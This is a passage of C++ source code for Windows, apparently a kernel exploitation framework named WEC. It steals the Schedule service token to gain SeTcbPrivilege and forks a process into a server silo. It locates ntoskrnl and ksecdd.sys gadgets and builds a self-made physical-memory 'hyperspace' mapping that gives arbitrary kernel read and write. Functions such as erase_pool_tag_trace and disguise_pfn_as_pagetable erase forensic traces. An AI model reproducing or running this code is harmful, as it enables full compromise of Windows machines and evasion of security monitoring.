            NTSTATUS st = NtSetInformationJobObject(Job, JobObjectExtendedLimitInformation, &info, sizeof(info));
            if (!NT_SUCCESS(st)) printf("[!] silo: set_limit = 0x%lX\n", (unsigned long)(uint32_t)st);
            return NT_SUCCESS(st);
        }

        BOOL convert_job_to_silo(IN HANDLE Job) {
            NTSTATUS st = NtSetInformationJobObject(Job, JobObjectCreateSilo, NULL, 0);
            if (!NT_SUCCESS(st)) printf("[!] silo: convert = 0x%lX\n", (unsigned long)(uint32_t)st);
            return NT_SUCCESS(st);
        }

        BOOL assign_process(IN HANDLE Job, IN HANDLE Process) {
            NTSTATUS st = NtAssignProcessToJobObject(Job, Process);
            if (!NT_SUCCESS(st)) printf("[!] silo: assign = 0x%lX\n", (unsigned long)(uint32_t)st);
            return NT_SUCCESS(st);
        }

        BOOL set_root_directory(IN HANDLE Job, IN DWORD RootDirectoryFlags) {
            SILOOBJECT_ROOT_DIRECTORY sro = { 0 };
            sro.ControlFlags = RootDirectoryFlags;
            NTSTATUS st = NtSetInformationJobObject(Job, (JOBOBJECTINFOCLASS)JobObjectSiloRootDirectory, &sro, sizeof(sro));
            if (NT_SUCCESS(st)) return TRUE;
            if (RootDirectoryFlags & SILO_OBJECT_ROOT_DIRECTORY_SHADOW_DOS_DEVICES) {
                sro.ControlFlags = RootDirectoryFlags & ~SILO_OBJECT_ROOT_DIRECTORY_SHADOW_DOS_DEVICES;
                st = NtSetInformationJobObject(Job, (JOBOBJECTINFOCLASS)JobObjectSiloRootDirectory, &sro, sizeof(sro));
                if (NT_SUCCESS(st)) return TRUE;
            }
            printf("[!] silo: NtSetInformationJobObject(RootDir) = 0x%lX flags=0x%lX\n",
                   (unsigned long)(uint32_t)st, (unsigned long)RootDirectoryFlags);
            return FALSE;
        }

        BOOL create_silo(OUT PHANDLE Silo) {
            BOOL bResult = FALSE;
            HANDLE hJob = NULL;
            *Silo = NULL;

            if (!this->create_job(&hJob, JOB_OBJECT_ALL_ACCESS)) { printf("[!] silo: create_job failed\n"); goto exit; }
            if (!this->set_limit_flags(hJob, JOB_OBJECT_LIMIT_SILO_READY)) { printf("[!] silo: set_limit_flags failed\n"); goto exit; }
            if (!this->convert_job_to_silo(hJob)) { printf("[!] silo: convert_job_to_silo failed\n"); goto exit; }
            if (!this->assign_process(hJob, (HANDLE)-7)) { printf("[!] silo: assign_process failed\n"); goto exit; }
            if (!this->set_root_directory(hJob, SILO_OBJECT_ROOT_DIRECTORY_ALL)) { printf("[!] silo: set_root_directory failed\n"); goto exit; }

            *Silo = hJob;
            bResult = TRUE;

        exit:
            return bResult;
        }

        BOOL set_system_root(IN HANDLE Job, IN OPTIONAL LPCWSTR SystemRoot) {
            BOOL bResult = FALSE;
            WCHAR wszWindowsDirectory[MAX_PATH];
            DWORD dwWindowsDirectoryLength;
            PUNICODE_STRING pusSystemRoot = NULL;
            NTSTATUS status;

            if (!SystemRoot)
            {
                if (!GetWindowsDirectoryW(wszWindowsDirectory, MAX_PATH))
                    goto exit;

                dwWindowsDirectoryLength = (DWORD)wcslen(wszWindowsDirectory);
                if (dwWindowsDirectoryLength && wszWindowsDirectory[dwWindowsDirectoryLength - 1] == '\\')
                    wszWindowsDirectory[dwWindowsDirectoryLength - 1] = '\0';
            }

            if (!(pusSystemRoot = (PUNICODE_STRING)malloc(sizeof(*pusSystemRoot)))) goto exit;
            memset(pusSystemRoot, 0, sizeof(*pusSystemRoot));
            if (!RtlCreateUnicodeString(pusSystemRoot, SystemRoot ? SystemRoot : wszWindowsDirectory))
                goto exit;

            status = NtSetInformationJobObject(Job, (JOBOBJECTINFOCLASS)JobObjectSiloSystemRoot, pusSystemRoot, sizeof(*pusSystemRoot));
            if (!NT_SUCCESS(status))
                goto exit;

            bResult = TRUE;

        exit:
            if (pusSystemRoot)
            {
                if (pusSystemRoot->Buffer)
                    RtlFreeUnicodeString(pusSystemRoot);
                free(pusSystemRoot);
            }
            return bResult;
        }

        BOOL query_root_directory(IN HANDLE Job, OUT LPWSTR* RootDirectory) {
            BOOL bResult = FALSE;
            ULONG len = 0;
            PSILOOBJECT_ROOT_DIRECTORY psrd = NULL;
            const DWORD dwBufferSize = 0x1000;
            LPWSTR pwszRootDirectory = NULL;
            DWORD dwRootDirectoryLength;
            NTSTATUS status;

            *RootDirectory = NULL;

            if (!(psrd = (PSILOOBJECT_ROOT_DIRECTORY)malloc(dwBufferSize))) goto exit;
            memset(psrd, 0, dwBufferSize);
            status = NtQueryInformationJobObject(Job, (JOBOBJECTINFOCLASS)JobObjectSiloRootDirectory, psrd, dwBufferSize, &len);
            if (!NT_SUCCESS(status))
                goto exit;

            dwRootDirectoryLength = (DWORD)wcslen(psrd->Path.Buffer);
            if (!(pwszRootDirectory = (LPWSTR)malloc((dwRootDirectoryLength + 1) * sizeof(*pwszRootDirectory)))) goto exit;
            memset(pwszRootDirectory, 0, (dwRootDirectoryLength + 1) * sizeof(*pwszRootDirectory));
            StringCchPrintfW(pwszRootDirectory, dwRootDirectoryLength + 1, L"%ws", psrd->Path.Buffer);
            *RootDirectory = pwszRootDirectory;
            bResult = TRUE;

        exit:
            if (!bResult && pwszRootDirectory) free(pwszRootDirectory);
            if (psrd) free(psrd);
            return bResult;
        }

        BOOL create_device_directory(IN LPWSTR RootDirectory) {
            BOOL bResult = FALSE;
            UNICODE_STRING usDevicePath = { 0 }, usSiloDevicePath = { 0 };
            OBJECT_ATTRIBUTES oa = { 0 };
            HANDLE hDeviceDirectory = NULL, hSiloDeviceDirectory = NULL;
            WCHAR wszSiloDevicePath[MAX_PATH] = { 0 };

            RtlInitUnicodeString(&usDevicePath, L"\\Device");
            InitializeObjectAttributes(&oa, &usDevicePath, OBJ_CASE_INSENSITIVE, NULL, NULL);

            NTSTATUS status = NtOpenDirectoryObject(&hDeviceDirectory, MAXIMUM_ALLOWED, &oa);
            if (!NT_SUCCESS(status))
                goto exit;

            StringCchPrintfW(wszSiloDevicePath, MAX_PATH, L"%ws\\Device", RootDirectory);
            RtlInitUnicodeString(&usSiloDevicePath, wszSiloDevicePath);
            InitializeObjectAttributes(&oa, &usSiloDevicePath, OBJ_CASE_INSENSITIVE | OBJ_PERMANENT | OBJ_OPENIF, NULL, NULL);

            status = NtCreateDirectoryObjectEx(&hSiloDeviceDirectory, MAXIMUM_ALLOWED, &oa, hDeviceDirectory, 0);
            if (!NT_SUCCESS(status))
                goto exit;

            bResult = TRUE;

        exit:
            if (hSiloDeviceDirectory) NtClose(hSiloDeviceDirectory);
            if (hDeviceDirectory) NtClose(hDeviceDirectory);
            return bResult;
        }

        BOOL initialize(IN HANDLE Job, IN HANDLE DeleteEvent) {
            SERVERSILO_INIT_INFORMATION init = { 0 };
            init.DeleteEvent = DeleteEvent;
            init.IsDownlevelContainer = FALSE;

            NTSTATUS status = NtSetInformationJobObject(Job, (JOBOBJECTINFOCLASS)JobObjectServerSiloInitialize, &init, sizeof(init));
            if (status == STATUS_INFO_LENGTH_MISMATCH)
                status = NtSetInformationJobObject(Job, (JOBOBJECTINFOCLASS)JobObjectServerSiloInitialize, &DeleteEvent, sizeof(DeleteEvent));

            return NT_SUCCESS(status);
        }

        BOOL terminate(IN HANDLE Job, IN NTSTATUS ExitStatus) {
            return NT_SUCCESS(NtTerminateJobObject(Job, ExitStatus));
        }

        BOOL close(IN HANDLE Job) {
            return NT_SUCCESS(NtClose(Job));
        }
    };


    // --- Output structs for introspection functions ---
    struct process_entry {
        uint64_t pid;
        uint64_t parent_pid;
        uint64_t cr3;
        uint64_t create_time;
        char image_name[16];
    };

    struct module_entry {
        uint64_t base;
        uint32_t size;
        wchar_t name[256];
    };

    struct memory_region {
        uint64_t base;
        uint64_t size;
        bool write;
        bool execute;
    };

    // --- WEC (core class) --- forward declaration
    class WEC;
    namespace bitmap { class Sentinel; }
    static uint64_t load_offset_shcore_shared_memory(uint64_t* shared_memory);

    struct ksec_tag_counts {
        uint32_t paged_allocs, paged_frees;
        uint32_t nonpaged_allocs, nonpaged_frees;
    };

    struct bitmap_failure_info {
        uint32_t attempt{};
        uint32_t max_attempts{};
        uint32_t stage{};
        uint32_t detail{};
        uint32_t win32_error{};
        uint32_t os_build{};
        uint32_t session_id{};
        uint32_t direct_slots{};
        uint32_t slot_arrays{};
        uint32_t states{};
        uint32_t globals_checked{};
        uint32_t candidates_checked{};
        uint32_t manager_checks{};
        uint32_t manager_matches{};
        uint32_t validation_failures{};
        uint32_t address_space{}; // 1=process, 2=system
        uint32_t flags{};
        uint32_t post_verify_failed{};
    };

    struct kernel_thread_layout_info {
        uint32_t process_id{};
        uint32_t thread_id{};
        uint32_t initial_stack{};
        uint32_t teb{};
        uint32_t terminating_flags{};
        uint32_t terminating_mask{};
        uint32_t timestamp{};
        uint32_t checksum{};
        uint32_t image_size{};

        bool valid() const noexcept {
            return process_id && thread_id && initial_stack && teb &&
                terminating_flags && terminating_mask && timestamp &&
                image_size;
        }
    };

    class WEC {

    public:
        pdpte_1gb_64* pdptes{};
        uintptr_t hyperspace_ptr{};
        uintptr_t pml4e_entry_index{};
        uintptr_t system_dtb{};
        uintptr_t dtb{};
        hyperspace_status status{};
        uint32_t hyperspace_depth{};
        pml4e_64 cached_dirbase[512]{};
        uintptr_t shcore_offset_shared{};
        uintptr_t local_shared_memory{};
        HANDLE dwm_handle{};
        wec_error last_error{};
        uint64_t pdptes_phys{};
        uint64_t pdptes_original_mmpfn[6]{};
        bool pdptes_disguised{};
        ksec_tag_counts ksec_tag_delta_{};
        uint64_t lookaside_backup_[6]{};
        bool lookaside_backup_valid_{};
        bool lookaside_backup_head_valid_{};
        bitmap_failure_info bitmap_failure_{};

        // Optional short-lived PML4 publication through an external primitive
        // (BitmapSentinel). No process PTE or user alias points at the CR3 page.
        using pml4e_read_fn = bool(*)(void*, uint64_t&);
        using pml4e_write_fn = bool(*)(void*, uint64_t);
        void* hyperspace_pml4e_context_{};
        pml4e_read_fn hyperspace_pml4e_read_{};
        pml4e_write_fn hyperspace_pml4e_write_{};
        uint64_t hyperspace_pml4e_value_{};
        bool hyperspace_pml4e_switched_{};
        bool hyperspace_pml4e_published_{};

        wec_error get_last_error() const { return last_error; }
        const char* get_last_error_string() const { return error_string(last_error); }
        const bitmap_failure_info& get_bitmap_failure_info() const noexcept {
            return bitmap_failure_;
        }
        uint64_t kernel_base() const { return m_kernel_base; }
        const kernel_thread_layout_info& kernel_thread_layout() const noexcept {
            return kernel_thread_layout_;
        }
        uint32_t kernel_ps_loaded_module_list_rva() const noexcept {
            return m_loaded_module_list_offset;
        }
        uint32_t kernel_ps_initial_system_process_rva() const noexcept {
            return m_initial_system_process_offset;
        }
        uint32_t kernel_ps_get_process_peb_rva() const noexcept {
            return m_process_peb_offset;
        }
        uint32_t kernel_mm_get_virtual_for_physical_rva() const noexcept {
            return m_ptov_offset;
        }
        uint32_t kernel_ps_get_process_id_rva() const noexcept {
            return m_pid_offset;
        }

        WEC() {
            BYTE readGadgetPattern[] = PATTERN_READ_MEMORY;
            BYTE writeGadgetPattern[] = PATTERN_WRITE_MEMORY;
            BYTE LookasideGadgetPattern[] = LOOKASIDE_CALL_PATTERN_FINDER;

            HANDLE hScheduleToken = NULL;
            HMODULE hKernel = NULL;
            bool impersonating = false;

            if (!enable_privilege(NULL, L"SeImpersonatePrivilege") || !enable_privilege(NULL, L"SeDebugPrivilege")) {
                last_error = wec_error::privilege_failed; goto exit;
            }
            if (!open_service_token(L"Schedule", &hScheduleToken)) {
                last_error = wec_error::service_token_failed; goto exit;
            }
            if (!enable_privilege(hScheduleToken, L"SeTcbPrivilege")) {
                last_error = wec_error::tcb_privilege_failed; goto exit;
            }
            if (!enable_privilege(hScheduleToken, L"SeLockMemoryPrivilege")) {
                last_error = wec_error::lock_mem_priv_failed; goto exit;
            }
            if (!impersonate_token(hScheduleToken)) {
                last_error = wec_error::impersonate_failed; goto exit;
            }
            impersonating = true;
            if (!current_setup_token_ready()) {
                last_error = wec_error::impersonate_failed; goto exit;
            }
            CloseHandle(hScheduleToken);
            hScheduleToken = NULL;
            parent_pid = GetCurrentProcessId();

            status = hyperspace_status::not_ready;
            if (!find_kernel_module_base("ntoskrnl.exe", &m_kernel_base)) { last_error = wec_error::kernel_module_not_found; goto exit; }
            if (!find_kernel_module_base("ksecdd.sys", &m_ksec_base)) { last_error = wec_error::kernel_module_not_found; goto exit; }
            if (!find_ref_offset(L"drivers\\ksecdd.sys", LookasideGadgetPattern, sizeof(LookasideGadgetPattern), &m_lookaside_offset)) { last_error = wec_error::gadget_not_found; goto exit; }
            hKernel = LoadLibraryExW(L"ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
            if (!hKernel) { last_error = wec_error::export_resolve_failed; goto exit; }
            if (!find_gadget_offset(hKernel, readGadgetPattern, sizeof(readGadgetPattern), &m_read_gadget_offset)) { last_error = wec_error::gadget_not_found; goto exit; }
            if (!find_gadget_offset(hKernel, writeGadgetPattern, sizeof(writeGadgetPattern), &m_write_gadget_offset)) { last_error = wec_error::gadget_not_found; goto exit; }
            {
                bool ok = resolve_kernel_export(hKernel, "FsRtlInitializeOplock", &m_ret0_offset)
                    && resolve_kernel_export(hKernel, "MmGetVirtualForPhysical", &m_ptov_offset)
                    && resolve_kernel_export(hKernel, "PsGetProcessId", &m_pid_offset)
                    && resolve_kernel_export(hKernel, "PsGetProcessDebugPort", &m_debug_port_offset)
                    && resolve_kernel_export(hKernel, "PsGetProcessImageFileName", &m_image_name_fn_offset)
                    && resolve_kernel_export(hKernel, "PsGetProcessCreateTimeQuadPart", &m_create_time_fn_offset)
                    && resolve_kernel_export(hKernel, "PsGetProcessInheritedFromUniqueProcessId", &m_parent_pid_fn_offset)
                    && resolve_kernel_export(hKernel, "PsLoadedModuleList", &m_loaded_module_list_offset)
                    && resolve_kernel_export(hKernel, "PsInitialSystemProcess", &m_initial_system_process_offset)
                    && resolve_kernel_export(hKernel, "PsGetProcessPeb", &m_process_peb_offset)
                    && resolve_kernel_thread_layout(hKernel, kernel_thread_layout_);
                FreeLibrary(hKernel);
                hKernel = NULL;
                if (!ok) { last_error = wec_error::export_resolve_failed; goto exit; }
            }
            shcore_offset_shared = load_offset_shcore_shared_memory(&local_shared_memory);
            m_ret0_addr = m_kernel_base + m_ret0_offset;
            m_lookaside_addr = m_ksec_base + m_lookaside_offset;
            m_read_gadget_addr = m_kernel_base + m_read_gadget_offset;
            m_write_gadget_addr = m_kernel_base + m_write_gadget_offset;
            m_ptov_addr = m_ptov_offset + m_kernel_base;
            return;

        exit:
            if (hKernel)
                FreeLibrary(hKernel);
            if (hScheduleToken)
                CloseHandle(hScheduleToken);
            if (impersonating)
                RevertToSelf();
            return;
        }

        bool has_lock_memory_privilege2() {
            // Check thread token first, fall back to process token
            HANDLE token = NULL;
            if (!OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, FALSE, &token))
                OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);

            if (!token) {
                printf("[priv] failed to open any token (err: %lu)\n", GetLastError());
                return false;
            }

            LUID luid = {};
            LookupPrivilegeValue(NULL, L"SeLockMemoryPrivilege", &luid);

            // Query all privileges on the token
            DWORD size = 0;
            GetTokenInformation(token, TokenPrivileges, NULL, 0, &size);
            auto* privs = (TOKEN_PRIVILEGES*)malloc(size);
            GetTokenInformation(token, TokenPrivileges, privs, size, &size);

            for (DWORD i = 0; i < privs->PrivilegeCount; i++) {
                if (privs->Privileges[i].Luid.LowPart == luid.LowPart &&
                    privs->Privileges[i].Luid.HighPart == luid.HighPart) {
                    DWORD attrs = privs->Privileges[i].Attributes;
                    CloseHandle(token);
                    return (attrs & SE_PRIVILEGE_ENABLED) != 0;
                }
            }

            printf("[priv] SeLockMemoryPrivilege not present in token at all\n");
            CloseHandle(token);
            return false;
        }

        bool re_impersonate_for_setup() {
            RevertToSelf();
            if (enable_privilege(NULL, L"SeImpersonatePrivilege") &&
                enable_privilege(NULL, L"SeDebugPrivilege")) {
                for (unsigned attempt = 0; attempt != 4; ++attempt) {
                    HANDLE token = NULL;
                    if (open_service_token(L"Schedule", &token)) {
                        const bool enabled =
                            enable_privilege(token, L"SeTcbPrivilege") &&
                            enable_privilege(token, L"SeLockMemoryPrivilege");
                        const bool impersonated = enabled &&
                            impersonate_token(token);
                        CloseHandle(token);
                        if (impersonated && current_setup_token_ready())
                            return true;
                        RevertToSelf();
                    }
                    SwitchToThread();
                }
            }

            last_error = wec_error::impersonate_failed;
            report_token_failure();
            return false;
        }

        bool setup() {
            PROCESS_INFORMATION pi = { 0 };

            if (!current_setup_token_ready()) {
                last_error = wec_error::impersonate_failed;
                report_token_failure();
                return false;
            }

            ksec_tag_counts tag_before{};
            query_ksec_tag(tag_before);

            silo = new ServerSilo();
            if (!silo->is_initialized()) {
                last_error = wec_error::silo_init_failed;
                goto exit;
            }

            m_initialized = true;

            if (!fork_into_silo(silo->get_handle(), &pi)) {
                last_error = wec_error::fork_failed;
                goto exit;
            }

            if (pi.hProcess) {
                pdptes = (pdpte_1gb_64*)alloc_nonpaged_64k(GetCurrentProcess());
                if (!pdptes) {
                    last_error = wec_error::pdptes_alloc_failed;
                    goto exit;
                }
                memset(pdptes, 0, sizeof(pdpte_1gb_64) * 512);

                int32_t exit_code{};
                NtWaitForSingleObject(pi.hProcess, FALSE, NULL);
                GetExitCodeProcess(pi.hProcess, (PDWORD)(&exit_code));
                {
                    if (pi.hProcess) NtClose(pi.hProcess);
                    if (pi.hThread) NtClose(pi.hThread);
                    if (silo) { delete silo; silo = nullptr; }
                }

                Sleep(100);

                ksec_tag_counts tag_after{};
                query_ksec_tag(tag_after);

                ksec_tag_delta_ = {};
                ksec_tag_delta_.paged_allocs = tag_after.paged_allocs - tag_before.paged_allocs;
                ksec_tag_delta_.paged_frees = tag_after.paged_frees - tag_before.paged_frees;
                ksec_tag_delta_.nonpaged_allocs = tag_after.nonpaged_allocs - tag_before.nonpaged_allocs;
                ksec_tag_delta_.nonpaged_frees = tag_after.nonpaged_frees - tag_before.nonpaged_frees;

                if (exit_code >= 0 && exit_code < 512) {
                    hyperspace_ptr = canonicalize_address(uint64_t(exit_code) << 39);
                    pml4e_entry_index = exit_code;
                    dtb = *(uint64_t*)pdptes;
                    system_dtb = *(uint64_t*)(pdptes + 1);
                    pdptes_phys = *(uint64_t*)(pdptes + 2);
                    // Covert channel lives in this page; enable_hyperspace() overwrites it.
                    // Entries 3-6: child lookaside snapshot (+0x10 depth, +0x14/+0x1C
                    // counters, +0x50). Entries 7-8 (validated by the magic in entry 9):
                    // pristine SLIST head captured before the child touched anything.
                    lookaside_backup_[0] = *(uint64_t*)(pdptes + 3);
                    lookaside_backup_[1] = *(uint64_t*)(pdptes + 4);
                    lookaside_backup_[2] = *(uint64_t*)(pdptes + 5);
                    lookaside_backup_[3] = *(uint64_t*)(pdptes + 6);
                    lookaside_backup_head_valid_ =
                        *(uint64_t*)(pdptes + 9) == kLookasideHeadBackupMagic;
                    lookaside_backup_[4] = lookaside_backup_head_valid_ ? *(uint64_t*)(pdptes + 7) : 0;
                    lookaside_backup_[5] = lookaside_backup_head_valid_ ? *(uint64_t*)(pdptes + 8) : 0;
                    lookaside_backup_valid_ = true;
                    status = hyperspace_status::ready;
                    get_system_eprocess();
                    cache_eprocess_offsets();

                    if (pdptes_phys) {
                        init_pfn_checker();
                        enable_hyperspace();
                        pdptes_disguised = disguise_pfn_as_pagetable(pdptes_phys, pdptes_original_mmpfn);
                        disable_hyperspace();
                    }

                    erase_pool_tag_trace();
                    restore_ksec_lookaside();

                    if (!revert_impersonation()) {
                        last_error = wec_error::revert_impersonate_failed;
                        goto exit;
                    }
                    disable_privilege(NULL, L"SeDebugPrivilege");
                    disable_privilege(NULL, L"SeImpersonatePrivilege");
                    const bool bitmap_initialized = initialize_bitmap_backend();
                    const bool bitmap_absent = bitmap_initialized &&
                        verify_hyperspace_pml4e_absent();
                    if (!bitmap_initialized || !bitmap_absent) {
                        if (bitmap_initialized && !bitmap_absent) {
                            bitmap_failure_.post_verify_failed = 1;
                            bitmap_failure_.stage = 15;
                        }
                        last_error = wec_error::bitmap_backend_failed;
                        const auto& d = bitmap_failure_;
                        printf("[WEC] backend stage=%u detail=%u attempt=%u/%u "
                               "os=%u win32=%lu flags=0x%X post=%u\n",
                            d.stage, d.detail, d.attempt, d.max_attempts,
                            d.os_build, (unsigned long)d.win32_error,
                            d.flags, d.post_verify_failed);
                        printf("[WEC] discovery session=%u slots=%u/%u states=%u "
                               "globals=%u candidates=%u checks=%u matches=%u "
                               "validation=%u space=%u\n",
                            d.session_id, d.direct_slots, d.slot_arrays,
                            d.states, d.globals_checked, d.candidates_checked,
                            d.manager_checks, d.manager_matches,
                            d.validation_failures, d.address_space);
                        printf("[WEC] mapping status=%d depth=%u switch=%u "
                               "published=%u absent=%u\n",
                            (int)status, hyperspace_depth,
                            has_short_lived_hyperspace() ? 1u : 0u,
                            hyperspace_pml4e_published_ ? 1u : 0u,
                            hyperspace_pml4e_absent() ? 1u : 0u);
                        shutdown_bitmap_backend();
                        goto exit;
                    }
                    init_hyperspace_locks();
                    remove_privilege(NULL, L"SeDebugPrivilege");
                    remove_privilege(NULL, L"SeImpersonatePrivilege");
                    return true;
                }
                else {
                    last_error = silo_exit_to_error(exit_code);
                    printf("[!] Child exit code: %d (0x%X)\n", exit_code, (unsigned)exit_code);
                    return false;
                }
            }
            else {
                Sleep(250);
                auto ret_value = silo_process();
                NtTerminateProcess((HANDLE)-1, ret_value);
            }
            return true;

        exit:
            m_initialized = false;
            destroy_hyperspace();
            RevertToSelf();
            remove_privilege(NULL, L"SeDebugPrivilege");
            remove_privilege(NULL, L"SeImpersonatePrivilege");
            if (silo) {
                delete silo;
                silo = nullptr;
            }
            return false;
        }

        ~WEC() {
            RevertToSelf();
            if (silo) {
                delete silo;
                silo = nullptr;
            }
            destroy_hyperspace();
            shutdown_bitmap_backend();
            return;
        }

        bool is_initialized() const { return m_initialized; }

        // setup() installs the existing BitmapSentinel implementation. These
        // methods keep its object private while exposing only the operations
        // needed by WEC and the pre-hyperspace frame boundary.
        bool initialize_bitmap_backend() noexcept;
        void shutdown_bitmap_backend() noexcept;
        bool bitmap_backend_ready() const noexcept;
        uint32_t bitmap_backend_build() const noexcept;
        uint32_t bitmap_scratch_error() const noexcept;
        uint32_t bitmap_scratch_error_stage() const noexcept;
        void bitmap_begin_translation_epoch() noexcept;
        bool bitmap_kread(uint64_t address, void* output,
                          size_t bytes) const noexcept;
        bool bitmap_kread_present(uint64_t address, void* output,
                                  size_t bytes) noexcept;
        bool bitmap_kwrite(uint64_t address, const void* input,
                           size_t bytes) const noexcept;
        uint64_t bitmap_translate(uint64_t address, uint64_t cr3) noexcept;
        size_t bitmap_rpm(uint64_t address, void* output, size_t bytes,
                          uint64_t cr3) noexcept;
        size_t bitmap_wpm(uint64_t address, const void* input, size_t bytes,
                          uint64_t cr3) noexcept;
        uint64_t bitmap_find_eprocess(uint32_t pid) const noexcept;
        uint64_t bitmap_process_dtb(uint32_t pid) const noexcept;
        uint64_t bitmap_process_peb(uint32_t pid) const noexcept;
        std::vector<module_entry> bitmap_enum_process_modules(
            uint32_t pid) noexcept;
        bool bitmap_compare_exchange_u64(
            uint64_t address, uint64_t expected, uint64_t desired,
            uint64_t cr3, uint64_t* observed = nullptr) noexcept;
        bool bitmap_exchange_u64(
            uint64_t address, uint64_t desired, uint64_t cr3,
            uint64_t* observed = nullptr) noexcept;
        bool bitmap_read_physical_u64(uint64_t physical,
                                      uint64_t* value) noexcept;
        bool bitmap_compare_exchange_physical_u64(
            uint64_t physical, uint64_t expected, uint64_t desired,
            uint64_t* observed = nullptr) noexcept;
        bool bitmap_exchange_physical_u64(
            uint64_t physical, uint64_t desired,
            uint64_t* observed = nullptr) noexcept;

        // Direct process lookup for callers that already own the short-lived
        // hyperspace aperture. Never opens the aperture and never falls back
        // to the bitmap backend.
        uint64_t mapped_find_eprocess(uint64_t pid) noexcept {
            return hyperspace_access_ready() ? find_eprocess(pid) : 0;
        }

        bool attach_hyperspace_pml4e_switch(
            void* context, pml4e_read_fn read, pml4e_write_fn write) noexcept {
            if (!context || !read || !write ||
                status != hyperspace_status::ready || hyperspace_depth ||
                !pdptes_phys || hyperspace_pml4e_switched_)
                return false;

            uint64_t current = 0;
            if (!read(context, current)) return false;
            if (!(current & 1) ||
                (current & 0x000FFFFFFFFFF000ull) !=
                    (pdptes_phys & 0x000FFFFFFFFFF000ull))
                return false;

            hyperspace_pml4e_context_ = context;
            hyperspace_pml4e_read_ = read;
            hyperspace_pml4e_write_ = write;
            hyperspace_pml4e_value_ = current;
            uint64_t verify = current;
            if (!write(context, 0) || !read(context, verify) || verify != 0) {
                hyperspace_pml4e_context_ = nullptr;
                hyperspace_pml4e_read_ = nullptr;
                hyperspace_pml4e_write_ = nullptr;
                hyperspace_pml4e_value_ = 0;
                return false;
            }
            hyperspace_pml4e_switched_ = true;
            hyperspace_pml4e_published_ = false;
            return true;
        }

        bool has_short_lived_hyperspace() const noexcept {
            return hyperspace_pml4e_switched_ &&
                hyperspace_pml4e_context_ && hyperspace_pml4e_read_ &&
                hyperspace_pml4e_write_;
        }

        __forceinline bool hyperspace_access_ready() const noexcept {
            return status == hyperspace_status::mapped &&
                hyperspace_depth != 0 &&
                (!has_short_lived_hyperspace() ||
                 hyperspace_pml4e_published_);
        }

        bool hyperspace_pml4e_absent() const noexcept {
            return has_short_lived_hyperspace() &&
                !hyperspace_pml4e_published_;
        }

        bool verify_hyperspace_pml4e_absent() const noexcept {
            if (!hyperspace_pml4e_absent()) return false;
            uint64_t value = ~0ull;
            return hyperspace_pml4e_read_(hyperspace_pml4e_context_, value) &&
                value == 0;
        }

        void enable_hyperspace() {
            if (status == hyperspace_status::mapped) {
                ++hyperspace_depth;
                return;
            }
            if (status == hyperspace_status::ready) {
                alignas(0x1000) static pdpte_1gb_64 tmpl[512]{};
                static bool is_set = false;
                if (!is_set) {
                    for (unsigned int i = 0; i < 512; i++) {
                        tmpl[i].flags = 0;
                        tmpl[i].present = true;
                        tmpl[i].write = true;
                        tmpl[i].supervisor = true;
                        tmpl[i].accessed = true;
                        tmpl[i].dirty = true;
                        tmpl[i].large_page = true;
                        tmpl[i].page_frame_number = i;
                        tmpl[i].execute_disable = true;
                    }
                    is_set = true;
                }
                memcpy(pdptes, tmpl, 0x1000);
                MemoryBarrier();
                acquire_hyperspace_locks();
                if (has_short_lived_hyperspace()) {
                    if (hyperspace_pml4e_published_ ||
                        !hyperspace_pml4e_write_(
                            hyperspace_pml4e_context_,
                            hyperspace_pml4e_value_)) {
                        hyperspace_pml4e_write_(
                            hyperspace_pml4e_context_, 0);
                        hyperspace_pml4e_published_ = false;
                        memset(pdptes, 0, 0x1000);
                        release_hyperspace_locks();
                        return;
                    }
                    hyperspace_pml4e_published_ = true;
                }
                status = hyperspace_status::mapped;
                hyperspace_depth = 1;
            }
        }

        void disable_hyperspace() {
            if (status == hyperspace_status::mapped) {
                if (hyperspace_depth > 1) {
                    --hyperspace_depth;
                    return;
                }
                if (has_short_lived_hyperspace()) {
                    while (!hyperspace_pml4e_write_(
                               hyperspace_pml4e_context_, 0))
                        YieldProcessor();
                    hyperspace_pml4e_published_ = false;
                    MemoryBarrier();
                }
                hyperspace_depth = 0;
                memset(pdptes, 0, 0x1000);
                release_hyperspace_locks();
                status = hyperspace_status::ready;
            }
        }

        // Resolve MmPfnDatabase and apply hardcoded _MMPFN layout for inline PFN checks.
        // MUST be called when hyperspace is NOT active (uses read_process_memory internally).
        bool init_pfn_checker() {
            if (pfn_check_.ready) return true;

            const uint64_t ptov_va = m_ptov_offset ?
                m_kernel_base + m_ptov_offset : 0;
            if (!ptov_va) return false;

            uint8_t code[0x40]{};
            if (read_process_memory(ptov_va, code, sizeof(code), system_dtb) !=
                sizeof(code))
                return false;
            uint64_t raw = 0;
            for (size_t i = 0; i + 10 <= sizeof(code); ++i) {
                // mov r64, imm64. MmGetVirtualForPhysical's first movabs is
                // MmPfnDatabase; scanning the opcode survives compiler/layout
                // movement across supported Windows builds.
                if (code[i] == 0x48 && code[i + 1] >= 0xB8 &&
                    code[i + 1] <= 0xBF) {
                    memcpy(&raw, code + i + 2, sizeof(raw));
                    break;
                }
            }
            pfn_check_.pfn_base = raw & ~0xFFFull;
            if (!pfn_check_.pfn_base) return false;

            // Hardcoded Win10/11 x64 _MMPFN layout
            pfn_check_.entry_size = 48;
            pfn_check_.ploc_offset = 0x22;
            pfn_check_.ploc_bit = 0;
            pfn_check_.ploc_len = 3;
            pfn_check_.ready = true;
            return true;
        }

        // Inline PFN page safety check — REQUIRES hyperspace already active.
        // Uses hvtop() (never calls enable/disable_hyperspace) to resolve the PFN
        // entry's kernel VA, then validates PageLocation, ReferenceCount, and PteAddress.
        bool is_phys_safe(uint64_t phys_addr) noexcept {
            if (!hyperspace_access_ready()) return false;
            if (!pfn_check_.ready) return true; // no PFN data → optimistic fallback

            uint64_t pfn_index = phys_addr >> 12;
            uint64_t entry_base = pfn_check_.pfn_base
                + pfn_index * pfn_check_.entry_size;

            // Read 8 bytes at offset 0x20: ReferenceCount(u16) + e1 flags(PageLocation)
            // offset 0x20 is 8-byte aligned (entry_base is 8-byte aligned, 0x20 is 8-aligned)
            uint64_t refcnt_va = entry_base + 0x20;
            uint64_t hva = hvtop(refcnt_va, system_dtb);
            if (!hva) return false;

            uint64_t raw = *(const uint64_t*)hva;

            // ReferenceCount: first 2 bytes (offset 0x20-0x21)
            uint16_t refcnt = (uint16_t)(raw & 0xFFFF);
            if (refcnt == 0) return false;

            // e1 byte at offset 0x22: PageLocation(0:2), WriteInProg(3), Modified(4), ReadInProg(5), CacheAttribute(6:7)
